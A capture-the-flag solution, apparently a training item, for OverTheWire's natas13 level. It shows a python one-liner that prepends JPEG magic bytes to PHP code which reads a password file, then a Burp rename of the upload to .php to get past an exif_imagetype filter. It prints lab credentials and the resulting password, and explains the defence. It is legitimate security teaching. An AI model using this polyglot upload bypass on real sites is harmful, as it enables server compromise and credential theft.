INSTRUCTION:

http://natas13.natas.labs.overthewire.org
username: natas13   password: jmLTY0qiPZBbaKc9341cqPQZBJv7MQbY
Same upload form as natas12, but now it says "this time we only accept image files". Goal: natas14 password.

SOLUTION:

source: same .php-via-hidden-field trick as before is still possible, BUT they added a content check:
  if(exif_imagetype($_FILES['uploadedfile']['tmp_name']) == false) { echo "File is not an image"; }
exif_imagetype just sniffs the first few bytes of the file to guess the image type. it does NOT care what comes after. so i make a file that STARTS like an image and then continues with my php.

i prepend a JPEG magic header (FF D8 FF E0) in front of the php, so exif_imagetype sees "yep, jpeg" while php still happily runs the code that follows:

  python3 -c 'open("shell.php","wb").write(b"\xFF\xD8\xFF\xE0"+b"<?php echo file_get_contents(\"/etc/natas_webpass/natas14\"); ?>")'

then upload exactly like natas12: intercept with Burp and change the hidden "filename" field to end in .php. submit, click the resulting upload/xxxx.php link, and the magic bytes get printed as junk followed by:
Lg96M10TdfaPyVBkJdjymbllQ5L6qdl1

password for natas14:
Lg96M10TdfaPyVBkJdjymbllQ5L6qdl1

KNOWLEDGE:

magic bytes are the first few bytes of a file that identify its type (JPEG = FF D8 FF, PNG = 89 50 4E 47, etc). checks like exif_imagetype/getimagesize only look at those leading bytes, so a "polyglot" file that begins with valid image magic but contains php after it passes the check and still executes. content-sniffing is not enough on its own. you have to ALSO control the extension/where its stored and prevent execution. a file that is simultaneously a valid image and valid code is the classic upload-filter bypass.
